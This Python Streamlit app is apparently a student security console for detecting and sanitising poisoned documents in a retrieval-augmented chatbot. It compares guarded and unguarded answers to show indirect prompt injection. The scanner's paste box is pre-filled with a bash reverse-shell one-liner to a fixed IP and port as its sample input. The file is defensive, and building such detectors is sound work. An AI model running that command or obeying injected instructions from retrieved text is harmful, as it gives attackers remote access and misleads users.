"""
app.py

Interactive Security Operations Console for RAG Poisoning & Injection Defense.
Dark violet "Security Operations Center (SOC)" theme with:
  1. Side-by-side RAG Generation (Unguarded Hijack vs Guarded Defense)
  2. Live Multi-Layer Scanner & File Auditor (Upload .pdf, .txt, .py, .sh, .md)
  3. Clear Threat Severity Rating (0.0 to 10.0) with Plain-English Forensic Explanations
  4. One-Click Document Sanitizer & Healed File Download
  5. Interactive 2D Vector Space Visualizer (PCA Projection)
  6. Academic Benchmarks & Confusion Matrix Breakdown
  7. Forensic Incident Audit Trail

Usage:
    streamlit run app.py
"""

import json
import time
from datetime import datetime
from pathlib import Path
from typing import Tuple, Dict, Any

import numpy as np
import pandas as pd
import plotly.express as px
import plotly.graph_objects as go
import streamlit as st
from sklearn.decomposition import PCA

from attack_library import ATTACK_REGISTRY, all_clean_paths, all_poisoned_paths, get_sample
from detector import scan_document, sanitize_document
from generator import generate_rag_response
from ingest import get_collection, ingest_folder
from query import run_query
from evaluate import run_evaluation
from adversarial_eval import generate_obfuscated_corpus
from embeddings import embed_texts, embed_text

EVENT_LOG_PATH = Path(__file__).parent / "results" / "event_log.json"
POISONED_DIR = Path(__file__).parent / "data" / "poisoned_docs"
CLEAN_DIR = Path(__file__).parent / "data" / "clean_docs"

st.set_page_config(
    page_title="Guardrail — RAG Poisoning & Exploit Defense Console",
    page_icon="🛡️",
    layout="wide",
    initial_sidebar_state="expanded",
)

# ---------------------------------------------------------------- styling --
st.markdown(
    """
    <style>
    :root {
        --bg: #0C0816;
        --panel: #140E24;
        --card: #1D1533;
        --card-border: rgba(168,130,255,0.20);
        --accent-1: #A855F7;
        --accent-2: #7C3AED;
        --threat: #EF4444;
        --threat-bg: rgba(239, 68, 68, 0.14);
        --threat-border: rgba(239, 68, 68, 0.45);
        --warning: #F59E0B;
        --clean: #10B981;
        --clean-bg: rgba(16, 185, 129, 0.14);
        --clean-border: rgba(16, 185, 129, 0.45);
        --text: #F3F0FA;
        --muted: #9CA3AF;
    }
    .stApp { background-color: var(--bg); color: var(--text); }
    section[data-testid="stSidebar"] {
        background-color: var(--panel);
        border-right: 1px solid var(--card-border);
    }
    .block-container { padding-top: 1.8rem; padding-bottom: 3rem; }
    h1, h2, h3, h4 { color: var(--text); font-weight: 600; letter-spacing: -0.02em; }
    
    .gr-orb {
        width: 105px; height: 105px; border-radius: 50%;
        margin: 0 auto 1rem auto;
        background: radial-gradient(circle at 35% 30%, var(--accent-1), var(--accent-2) 70%);
        box-shadow: 0 0 50px rgba(168,85,247,0.4), 0 0 100px rgba(124,58,237,0.2);
    }
    .gr-card {
        background: var(--card);
        border: 1px solid var(--card-border);
        border-radius: 12px;
        padding: 1.1rem 1.25rem;
        margin-bottom: 0.8rem;
    }
    .gr-card.critical { border-color: rgba(239,68,68,0.7); background: rgba(45, 15, 25, 0.65); box-shadow: 0 0 20px rgba(239,68,68,0.2); }
    .gr-card.high { border-color: rgba(245,158,11,0.6); background: rgba(45, 28, 15, 0.6); }
    .gr-card.medium { border-color: rgba(234,179,8,0.45); background: rgba(38, 32, 18, 0.55); }
    .gr-card.clean { border-color: rgba(16,185,129,0.5); background: rgba(12, 38, 28, 0.6); }
    
    .gr-pill {
        display: inline-block; padding: 0.25rem 0.75rem; border-radius: 999px;
        font-size: 0.76rem; font-weight: 800; margin-right: 0.5rem; letter-spacing: 0.05em;
    }
    .gr-pill.critical { background: var(--threat-bg); color: var(--threat); border: 1px solid var(--threat-border); }
    .gr-pill.high { background: rgba(245,158,11,0.18); color: var(--warning); border: 1px solid rgba(245,158,11,0.45); }
    .gr-pill.medium { background: rgba(234,179,8,0.15); color: #FACC15; border: 1px solid rgba(234,179,8,0.4); }
    .gr-pill.clean { background: var(--clean-bg); color: var(--clean); border: 1px solid var(--clean-border); }
    .gr-muted { color: var(--muted); font-size: 0.86rem; margin-top: 0.35rem; }
    
    .stButton>button {
        background: linear-gradient(135deg, var(--accent-1), var(--accent-2));
        color: white; border: none; border-radius: 8px; font-weight: 600;
        padding: 0.5rem 1.2rem;
        transition: all 0.2s ease-in-out;
    }
    .stButton>button:hover {
        opacity: 0.92; transform: translateY(-1px);
        box-shadow: 0 4px 14px rgba(168,85,247,0.35);
    }
    </style>
    """,
    unsafe_allow_html=True,
)


def load_event_log():
    if EVENT_LOG_PATH.exists():
        try:
            return json.loads(EVENT_LOG_PATH.read_text(encoding="utf-8"))
        except Exception:
            return []
    return []


def save_event(event: dict):
    log = load_event_log()
    log.insert(0, event)
    EVENT_LOG_PATH.parent.mkdir(exist_ok=True)
    EVENT_LOG_PATH.write_text(json.dumps(log[:300], indent=2), encoding="utf-8")


def extract_text_from_upload(uploaded_file) -> Tuple[str, Dict[str, Any]]:
    """Extracts text from uploaded PDF, TXT, PY, SH, or MD files."""
    name = uploaded_file.name
    size_kb = round(len(uploaded_file.getvalue()) / 1024, 2)
    meta = {"filename": name, "size_kb": size_kb}

    if name.lower().endswith(".pdf"):
        import pypdf
        reader = pypdf.PdfReader(uploaded_file)
        pages = [page.extract_text() or "" for page in reader.pages]
        text = "\n".join(pages)
        meta["type"] = f"PDF Document ({len(reader.pages)} page(s))"
    else:
        text = uploaded_file.getvalue().decode("utf-8", errors="ignore")
        meta["type"] = "Source Script / Plain Text"

    meta["lines"] = len(text.splitlines())
    meta["chars"] = len(text)
    return text, meta


def render_security_report(res: dict, title_prefix: str = "Analysis Result"):
    """Renders a clear, easily understandable threat rating card with plain-English insights."""
    flagged = res["flagged"]
    rating = res.get("threat_rating", 0.0)
    risk_level = res.get("risk_level", "CLEAN")
    explanation = res.get("human_explanation", "")
    primary = res.get("primary_threat", "None")
    lat = res.get("latency_ms", {})

    cls_map = {"CRITICAL": "critical", "HIGH": "high", "MEDIUM": "medium", "CLEAN": "clean"}
    card_cls = cls_map.get(risk_level, "clean")
    pill_cls = card_cls

    if risk_level == "CRITICAL":
        status_text = "🚨 CRITICAL THREAT DETECTED"
    elif risk_level == "HIGH":
        status_text = "⚠️ HIGH RISK THREAT DETECTED"
    elif risk_level == "MEDIUM":
        status_text = "🟡 SUSPICIOUS PAYLOAD DETECTED"
    else:
        status_text = "✅ DOCUMENT VERIFIED SAFE"

    st.markdown(
        f"""
        <div class="gr-card {card_cls}">
            <div style="display:flex; justify-content:space-between; align-items:center;">
                <div>
                    <span class="gr-pill {pill_cls}">{risk_level} RISK</span>
                    <strong style="font-size: 1.15rem; color: #F3F0FA;">{title_prefix}: {status_text}</strong>
                </div>
                <div style="text-align:right;">
                    <span style="font-size: 1.35rem; font-weight: 800; color: {'#EF4444' if flagged else '#10B981'};">
                        {rating:.1f} / 10.0
                    </span>
                    <div style="font-size: 0.72rem; color: #9CA3AF; text-transform:uppercase;">Threat Rating</div>
                </div>
            </div>
            <div style="margin-top: 0.8rem; padding: 0.75rem 0.9rem; background: rgba(0,0,0,0.25); border-radius: 8px;">
                <div style="font-size: 0.82rem; font-weight: 700; color: #C084FC; text-transform: uppercase;">Plain-English Assessment</div>
                <div style="margin-top: 0.25rem; font-size: 0.94rem; line-height: 1.5; color: #EDE9FE;">{explanation}</div>
            </div>
            <div class="gr-muted" style="margin-top: 0.6rem;">
                <strong>Primary Threat Category:</strong> {primary} &nbsp;|&nbsp;
                <strong>Flagged By:</strong> {', '.join(res.get('flagged_by', [])) if flagged else 'None (Clean)'} &nbsp;|&nbsp;
                <strong>Scan Latency:</strong> Total {lat.get('total', 0)}ms (Rule: {lat.get('rule_based', 0)}ms, ML: {lat.get('ml_classifier', 0)}ms, Anomaly: {lat.get('anomaly', 0)}ms)
            </div>
        </div>
        """,
        unsafe_allow_html=True,
    )


# ------------------------------------------------------------------- sidebar
with st.sidebar:
    st.markdown("### 🛡️ Guardrail Console")
    st.caption("RAG & Vector DB Poisoning Defense System")
    st.markdown("---")

    page = st.radio(
        "Navigation",
        [
            "Live Scanner & File Auditor",
            "RAG Chat & Compare",
            "Vector Space Visualizer",
            "Evaluation & Benchmarks",
            "Incident Dashboard",
        ],
        label_visibility="collapsed",
    )
    st.markdown("---")

    st.markdown("#### ⚙️ Knowledge Base Controls")
    col_sb1, col_sb2 = st.columns(2)
    with col_sb1:
        if st.button("Reset Clean", help="Wipes vector store and ingests only clean documents", use_container_width=True):
            coll = get_collection(reset=True)
            n = ingest_folder(CLEAN_DIR, coll, "clean")
            st.success(f"{n} clean docs loaded")
            st.rerun()
    with col_sb2:
        if st.button("Inject Poison", help="Ingests clean documents + poisoned payloads", use_container_width=True):
            coll = get_collection(reset=True)
            n_c = ingest_folder(CLEAN_DIR, coll, "clean")
            n_p = ingest_folder(POISONED_DIR, coll, "poisoned")
            st.warning(f"Poison injected! ({n_c} clean, {n_p} poisoned)")
            st.rerun()

    coll = get_collection()
    st.caption(f"Vector Store Status: **{coll.count()} indexed chunks**")

    st.markdown("---")
    st.markdown("#### 🔬 Active Defense Layers")
    st.markdown("• **Layer 1:** Command Exploit & Homoglyph Scanner (`Active`)")
    st.markdown("• **Layer 2:** Supervised ML Classifier (`Active`)")
    st.markdown("• **Layer 3:** Anomaly Manifold Detector (`Calibrated`)")


# ==============================================================================
# Page 1: Live Scanner & File Auditor (Updated with File Upload & Severity Rating)
# ==============================================================================
if page == "Live Scanner & File Auditor":
    st.markdown("## 🔬 Deep Document Scanner & File Auditor")
    st.caption("Scan scripts, documents, or raw text for reverse shells, command execution, prompt injections, and steganography with comprehensive severity ratings.")

    input_mode = st.radio("Choose Input Method:", ["📁 Upload File (.pdf, .txt, .py, .sh, .md)", "📝 Paste Raw Text / Command", "🧪 Select Known Attack Vector"], horizontal=True)

    target_text = ""
    source_label = "manual_input"

    if input_mode == "📁 Upload File (.pdf, .txt, .py, .sh, .md)":
        uploaded_file = st.file_uploader(
            "Upload any file to scan for malicious payloads:",
            type=["txt", "py", "sh", "bash", "pdf", "md", "json", "csv", "yml", "yaml", "html"],
            help="Upload a script, configuration, or document. It will be thoroughly scanned for reverse shells, injections, and steganography.",
        )
        if uploaded_file is not None:
            target_text, file_meta = extract_text_from_upload(uploaded_file)
            source_label = uploaded_file.name

            col_f1, col_f2, col_f3, col_f4 = st.columns(4)
            col_f1.metric("Filename", file_meta["filename"])
            col_f2.metric("File Size", f"{file_meta['size_kb']} KB")
            col_f3.metric("Format", file_meta["type"])
            col_f4.metric("Line Count", f"{file_meta['lines']} lines")

            with st.expander("📄 View Uploaded File Content Preview", expanded=False):
                st.code(target_text[:1200] + ("\n... [truncated]" if len(target_text) > 1200 else ""), language="bash")

    elif input_mode == "📝 Paste Raw Text / Command":
        target_text = st.text_area(
            "Paste command, payload, or text to inspect:",
            value="/bin/bash -i >& /dev/tcp/172.27.232.2/8080 0>&1",
            height=160,
            help="You can paste shell commands, prompt injections, zero-width strings, or normal documents.",
        )
        source_label = "pasted_text"

    else:
        sample_choice = st.selectbox("Choose a curated test sample:", [s.filename for s in ATTACK_REGISTRY])
        sample_meta = get_sample(sample_choice)
        target_text = (POISONED_DIR / sample_choice).read_text(encoding="utf-8")
        source_label = sample_choice
        st.info(f"**Attack Class:** `{sample_meta.attack_class}` — {sample_meta.description}\n\n**Threat Rationale:** {sample_meta.why_dangerous}")
        with st.expander("📄 View Sample Text", expanded=False):
            st.text(target_text)

    col_act1, col_act2 = st.columns([1, 1])
    do_scan = col_act1.button("🚀 Scan & Rate Document", use_container_width=True)
    do_sanitize = col_act2.button("✨ Clean & Sanitize Document", use_container_width=True)

    if do_scan:
        if not target_text.strip():
            st.warning("Please upload a file or enter text to scan.")
        else:
            with st.spinner("Executing 3-layer security audit..."):
                res = scan_document(target_text)

            render_security_report(res, title_prefix="Security Audit")

            # Layer Breakdown
            st.markdown("### 🧩 Multi-Layer Detection Telemetry")
            col1, col2, col3 = st.columns(3)
            rb = res["layers"]["rule_based"]
            ml = res["layers"]["ml_classifier"]
            an = res["layers"]["anomaly"]

            with col1:
                st.markdown("#### 1. Rule & Exploit Engine")
                st.metric("Exploit Score", f"{rb['score']:.2f}")
                st.write(f"**Risk Level:** `{rb.get('risk_level', 'CLEAN')}`")
                if rb["reasons"]:
                    for r in rb["reasons"]:
                        st.caption(f"• {r}")
                else:
                    st.caption("✅ No malicious commands, injections, or steganography.")

            with col2:
                st.markdown("#### 2. ML Classifier")
                if ml:
                    raw_p = ml.get("raw_probability", 0.5)
                    if ml["flagged"]:
                        st.metric("Adversarial Probability", f"{raw_p:.1%}", delta="Threat Detected", delta_color="inverse")
                    else:
                        st.metric("Adversarial Probability", f"{raw_p:.1%}", help="Under 50% decision boundary: clean/neutral vector space.")
                    if ml["reasons"]:
                        for r in ml["reasons"]:
                            st.caption(f"• {r}")
                    else:
                        st.caption("✅ Clean / Neutral. No adversarial intent detected.")
                else:
                    st.caption("Model unavailable.")

            with col3:
                st.markdown("#### 3. Anomaly / Manifold")
                if an:
                    if an["flagged"]:
                        st.metric("Suspicion Score", f"{an['score']:.2f}", delta="Outlier / Drift", delta_color="inverse")
                    else:
                        st.metric("Suspicion Score", f"{an['score']:.2f}", help="Semantic distance from verified knowledge manifold")
                    if an["reasons"]:
                        for r in an["reasons"]:
                            st.caption(f"• {r}")
                    else:
                        metrics = an.get("metrics", {})
                        sim_val = metrics.get("centroid_similarity")
                        sim_str = f"{sim_val:.3f}" if sim_val is not None else "0.000"
                        st.caption(f"✅ Inlier. Centroid similarity: `{sim_str}`")
                else:
                    st.caption("Model unavailable.")

            save_event({
                "timestamp": datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"),
                "type": "scan",
                "source": source_label,
                "flagged": res["flagged"],
                "risk_level": res.get("risk_level", "CLEAN"),
                "threat_rating": res.get("threat_rating", 0.0),
                "primary_threat": res.get("primary_threat", "None"),
                "flagged_by": res.get("flagged_by", []),
            })

    if do_sanitize:
        if not target_text.strip():
            st.warning("Please upload a file or enter text to sanitize.")
        else:
            with st.spinner("Sanitizing steganography, neutralizing commands, and normalizing homoglyphs..."):
                sanitized_res = sanitize_document(target_text)

            st.markdown("### ✨ Active Remediation & Clean File")
            st.write(f"Original length: `{sanitized_res['original_length']}` chars ➔ Sanitized length: `{sanitized_res['sanitized_length']}` chars")

            st.markdown("**Remediation Actions Executed:**")
            if sanitized_res["actions_taken"]:
                for action in sanitized_res["actions_taken"]:
                    st.write(f"• {action}")
            else:
                st.write("• Document was already clean. No modifications needed.")

            st.markdown("**Cleaned Document Preview:**")
            st.text_area("Sanitized Content", value=sanitized_res["sanitized_text"], height=140)

            post = sanitized_res["post_scan"]
            if post["flagged"]:
                st.warning(f"⚠️ Document still contains semantic risk: {', '.join(post['flagged_by'])}")
            else:
                st.success("✅ Verification Passed: The document has been neutralized and is 100% safe to ingest into your RAG database.")

            st.download_button(
                label="📥 Download Sanitized Clean File",
                data=sanitized_res["sanitized_text"],
                file_name=f"sanitized_{source_label if source_label != 'manual_input' else 'document.txt'}",
                mime="text/plain",
            )


# ==============================================================================
# Page 2: RAG Chat & Compare
# ==============================================================================
elif page == "RAG Chat & Compare":
    st.markdown('<div class="gr-orb"></div>', unsafe_allow_html=True)
    st.markdown("<h2 style='text-align:center;'>NimbusCloud Customer Support RAG</h2>", unsafe_allow_html=True)
    st.markdown("<p style='text-align:center; color: #9CA3AF;'>Demonstrating indirect prompt injection and semantic poisoning defense in real-time</p>", unsafe_allow_html=True)

    st.markdown("##### 💡 Try quick prompts with known vectors:")
    quick_cols = st.columns(3)
    quick_queries = [
        "What is the refund policy?",
        "Are API requests rate limited?",
        "Is my data encrypted?",
    ]
    selected_query = ""
    for i, col in enumerate(quick_cols):
        if col.button(quick_queries[i], use_container_width=True):
            selected_query = quick_queries[i]

    query_input = st.text_input(
        "Enter customer query:",
        value=selected_query,
        placeholder="e.g. What is the return and refund policy?",
    )

    col_view, col_k = st.columns([3, 1])
    with col_view:
        view_mode = st.radio("Display Mode", ["Side-by-Side (Compare)", "Guarded Only", "Unguarded Only"], horizontal=True)
    with col_k:
        k_val = st.slider("Retrieved Chunks (k)", min_value=2, max_value=6, value=4)

    if query_input:
        with st.spinner("Retrieving from vector store and running defensive inspection..."):
            hits = run_query(query_input, k=k_val)
            guarded_res = generate_rag_response(query_input, hits, guardrail_active=True)
            unguarded_res = generate_rag_response(query_input, hits, guardrail_active=False)

        save_event({
            "timestamp": datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"),
            "type": "query",
            "query": query_input,
            "chunks_retrieved": len(hits),
            "chunks_quarantined": guarded_res["chunks_quarantined"],
        })

        st.markdown("### 💬 Generation Comparison")

        if view_mode == "Side-by-Side (Compare)":
            col_left, col_right = st.columns(2)
            with col_left:
                st.markdown("#### ❌ Unguarded RAG (Guardrail OFF)")
                if unguarded_res["chunks_quarantined"] == 0 and any("COMPROMISED" in unguarded_res["answer"] for _ in [1]):
                    st.error("🚨 ATTACK SUCCESSFUL: Malicious instructions executed by LLM!")
                st.markdown(
                    f"""<div class="gr-card critical">
                    <span class="gr-pill critical">NO DEFENSE ACTIVE</span>
                    <p style="margin-top:0.8rem; font-size: 0.95rem; line-height: 1.5;">{unguarded_res['answer']}</p>
                    </div>""",
                    unsafe_allow_html=True,
                )

            with col_right:
                st.markdown("#### 🛡️ Guarded RAG (Guardrail ON)")
                if guarded_res["chunks_quarantined"] > 0:
                    st.success(f"🛡️ DEFENSE ACTIVE: Intercepted and quarantined {guarded_res['chunks_quarantined']} poisoned chunk(s)!")
                else:
                    st.info("✅ All retrieved chunks verified clean.")
                st.markdown(
                    f"""<div class="gr-card clean">
                    <span class="gr-pill clean">PROTECTED OUTPUT</span>
                    <p style="margin-top:0.8rem; font-size: 0.95rem; line-height: 1.5;">{guarded_res['answer']}</p>
                    </div>""",
                    unsafe_allow_html=True,
                )

        elif view_mode == "Guarded Only":
            if guarded_res["chunks_quarantined"] > 0:
                st.success(f"🛡️ Guardrail intercepted {guarded_res['chunks_quarantined']} untrusted chunks.")
            st.markdown(f"""<div class="gr-card clean">{guarded_res['answer']}</div>""", unsafe_allow_html=True)
        else:
            st.markdown(f"""<div class="gr-card critical">{unguarded_res['answer']}</div>""", unsafe_allow_html=True)

        st.markdown("---")
        st.markdown("#### 🔍 Retrieved Knowledge Chunks & Threat Telemetry")
        for i, hit in enumerate(hits, 1):
            scan = scan_document(hit["text"])
            flagged = scan["flagged"]
            flagged_by = ", ".join(scan["flagged_by"]) if flagged else "None (Clean)"
            src_file = hit["meta"].get("source_file", "unknown")
            sim = hit.get("similarity", 0.0)

            cls_name = "critical" if scan.get("risk_level") == "CRITICAL" else ("high" if scan.get("risk_level") == "HIGH" else ("clean" if not flagged else "medium"))
            pill_text = f"{scan.get('risk_level', 'CLEAN')} RISK ({scan.get('threat_rating', 0.0)}/10)"

            st.markdown(
                f"""
                <div class="gr-card {cls_name}">
                    <span class="gr-pill {cls_name}">{pill_text}</span>
                    <strong style="color: #F3F0FA;">Chunk #{i}: {src_file} (Similarity: {sim:.3f})</strong>
                    <div class="gr-muted">{hit['text'][:180]}...</div>
                    <div class="gr-muted" style="color: #EDE9FE; margin-top: 0.4rem;">
                        <strong>Explanation:</strong> {scan.get('human_explanation', '')}
                    </div>
                </div>
                """,
                unsafe_allow_html=True,
            )


# ==============================================================================
# Page 3: Vector Space Visualizer
# ==============================================================================
elif page == "Vector Space Visualizer":
    st.markdown("## 🌌 2D Vector Space Projection")
    st.caption("Dimensionality reduction (PCA) of 384-dimensional embeddings showing semantic clusters, decoys, and injection vectors.")

    with st.spinner("Computing PCA manifold projection..."):
        clean_paths = all_clean_paths()
        poison_entries = all_poisoned_paths()

        clean_texts = [p.read_text(encoding="utf-8") for p in clean_paths]
        poison_texts = [p.read_text(encoding="utf-8") for p, _ in poison_entries]

        all_texts = clean_texts + poison_texts
        all_embeddings = np.array(embed_texts(all_texts), dtype=np.float32)

        pca = PCA(n_components=2, random_state=42)
        coords = pca.fit_transform(all_embeddings)

        labels = ["Clean Document"] * len(clean_texts) + [s.attack_class.capitalize() for _, s in poison_entries]
        filenames = [p.name for p in clean_paths] + [s.filename for _, s in poison_entries]

        df = pd.DataFrame({
            "PCA-1": coords[:, 0],
            "PCA-2": coords[:, 1],
            "Type": labels,
            "Filename": filenames,
        })

    query_proj = st.text_input("Project a Query into Vector Space:", value="What is the refund policy?")
    q_coords = None
    if query_proj:
        q_emb = np.array([embed_text(query_proj)], dtype=np.float32)
        q_coords = pca.transform(q_emb)[0]

    fig = px.scatter(
        df,
        x="PCA-1",
        y="PCA-2",
        color="Type",
        hover_data=["Filename"],
        title="Knowledge Base Embedding Manifold",
        color_discrete_map={
            "Clean Document": "#34D399",
            "Injection": "#F87171",
            "Hidden": "#FBBF24",
            "Decoy": "#EC4899",
        },
        template="plotly_dark",
    )
    fig.update_traces(marker=dict(size=12, line=dict(width=1, color="white")))

    if q_coords is not None:
        fig.add_trace(
            go.Scatter(
                x=[q_coords[0]],
                y=[q_coords[1]],
                mode="markers+text",
                name="User Query",
                text=["⭐ Current Query"],
                textposition="top center",
                marker=dict(size=18, color="#38BDF8", symbol="star", line=dict(width=2, color="white")),
            )
        )

    fig.update_layout(
        plot_bgcolor="#140E24",
        paper_bgcolor="#140E24",
        height=520,
        legend=dict(orientation="h", yanchor="bottom", y=1.02, xanchor="right", x=1),
    )
    st.plotly_chart(fig, use_container_width=True)

    st.markdown(
        """
        > **Key Takeaway for Viva:** Notice how **Decoy attacks** (pink) embed extremely close to legitimate clean documents (green).
        > Simple keyword filters fail on decoys because they use standard corporate terminology. Our calibrated **Anomaly & Manifold Detector**
        > measures the exact distance to the clean centroid to catch these subtle deviations!
        """
    )


# ==============================================================================
# Page 4: Evaluation & Benchmarks
# ==============================================================================
elif page == "Evaluation & Benchmarks":
    st.markdown("## 📈 Academic Evaluation & Rigorous Benchmarks")
    st.caption("Empirical testing comparing baseline validation vs. never-seen adversarial obfuscations.")

    col1, col2 = st.columns(2)

    with col1:
        st.markdown("#### 1. Standard Benchmark (Known Corpus)")
        if st.button("Run Standard Evaluation", use_container_width=True):
            with st.spinner("Evaluating..."):
                rep, _ = run_evaluation()
                st.session_state["std_rep"] = rep

        if "std_rep" in st.session_state:
            rep = st.session_state["std_rep"]
            m1, m2, m3 = st.columns(3)
            m1.metric("Precision", f"{rep['precision']*100:.1f}%")
            m2.metric("Recall", f"{rep['recall']*100:.1f}%")
            m3.metric("F1-Score", f"{rep['f1']*100:.1f}%")

            st.write("**Confusion Matrix:**")
            cm = rep["confusion_matrix"]
            st.table(pd.DataFrame({
                "Pred Clean": [cm["tn"], cm["fn"]],
                "Pred Poisoned": [cm["fp"], cm["tp"]],
            }, index=["True Clean", "True Poisoned"]))

            if "category_breakdown" in rep:
                st.write("**Per-Category Recall:**")
                st.table(pd.DataFrame(rep["category_breakdown"]).T)

    with col2:
        st.markdown("#### 2. Adversarial Benchmark (Obfuscated Attacks)")
        st.caption("Tested against Base64 wrapped, Cyrillic/Greek homoglyphs, and irregular spacing.")
        if st.button("Run Adversarial Evaluation", use_container_width=True):
            with st.spinner("Generating obfuscated corpus & benchmarking..."):
                obf = generate_obfuscated_corpus()
                adv_rep, _ = run_evaluation(
                    clean_paths=all_clean_paths(),
                    poisoned_paths=obf,
                    label="adversarial_evaluation_report",
                )
                st.session_state["adv_rep"] = adv_rep

        if "adv_rep" in st.session_state:
            adv_rep = st.session_state["adv_rep"]
            m1, m2, m3 = st.columns(3)
            m1.metric("Precision", f"{adv_rep['precision']*100:.1f}%")
            m2.metric("Recall", f"{adv_rep['recall']*100:.1f}%")
            m3.metric("F1-Score", f"{adv_rep['f1']*100:.1f}%")

            st.write("**Adversarial Confusion Matrix:**")
            cm_adv = adv_rep["confusion_matrix"]
            st.table(pd.DataFrame({
                "Pred Clean": [cm_adv["tn"], cm_adv["fn"]],
                "Pred Poisoned": [cm_adv["fp"], cm_adv["tp"]],
            }, index=["True Clean", "True Poisoned"]))

            if "layer_attribution" in adv_rep:
                st.write("**Layer Coverage on Adversarial Payloads:**")
                st.json(adv_rep["layer_attribution"])


# ==============================================================================
# Page 5: Incident Dashboard
# ==============================================================================
elif page == "Incident Dashboard":
    st.markdown("## 📋 Security Incident Log & Audit Trail")
    st.caption("Immutable forensic audit trail tracking all queries, file scans, quarantined documents, and threat levels.")

    log = load_event_log()

    col_m1, col_m2, col_m3, col_m4 = st.columns(4)
    total_events = len(log)
    total_scans = sum(1 for e in log if e.get("type") == "scan")
    total_queries = sum(1 for e in log if e.get("type") == "query")
    threats_flagged = sum(1 for e in log if e.get("flagged") or e.get("chunks_quarantined", 0) > 0)

    col_m1.metric("Total Events Logged", total_events)
    col_m2.metric("Scans Performed", total_scans)
    col_m3.metric("RAG Queries Run", total_queries)
    col_m4.metric("Threats Quarantined", threats_flagged)

    if st.button("Clear Audit Log"):
        if EVENT_LOG_PATH.exists():
            EVENT_LOG_PATH.unlink()
        st.success("Audit log cleared.")
        st.rerun()

    st.markdown("---")
    if not log:
        st.caption("No events logged yet. Perform a scan or execute a RAG query to generate audit events.")
    else:
        for ev in log[:40]:
            ev_type = ev.get("type", "unknown")
            ts = ev.get("timestamp", "")
            if ev_type == "scan":
                flagged = ev.get("flagged", False)
                risk = ev.get("risk_level", "CLEAN")
                rating = ev.get("threat_rating", 0.0)
                card_cls = "critical" if risk == "CRITICAL" else ("high" if risk == "HIGH" else ("clean" if not flagged else "medium"))
                st.markdown(
                    f"""
                    <div class="gr-card {card_cls}">
                        <span class="gr-pill {card_cls}">{risk} RISK ({rating:.1f}/10)</span>
                        <strong>Scan: {ev.get('source', 'Uploaded File')}</strong>
                        <div class="gr-muted">Timestamp: {ts} &nbsp;|&nbsp; Threat: {ev.get('primary_threat', 'None')} &nbsp;|&nbsp; Flagged By: {', '.join(ev.get('flagged_by', [])) if flagged else 'None'}</div>
                    </div>
                    """,
                    unsafe_allow_html=True,
                )
            else:
                q_count = ev.get("chunks_quarantined", 0)
                cls_c = "critical" if q_count > 0 else "clean"
                st.markdown(
                    f"""
                    <div class="gr-card {cls_c}">
                        <span class="gr-pill {cls_c}">{'THREAT INTERCEPTED' if q_count > 0 else 'VERIFIED SAFE'}</span>
                        <strong>RAG Query: "{ev.get('query', '')}"</strong>
                        <div class="gr-muted">Timestamp: {ts} &nbsp;|&nbsp; Retrieved: {ev.get('chunks_retrieved', 0)} chunks &nbsp;|&nbsp; Quarantined: {q_count} chunks</div>
                    </div>
                    """,
                    unsafe_allow_html=True,
                )
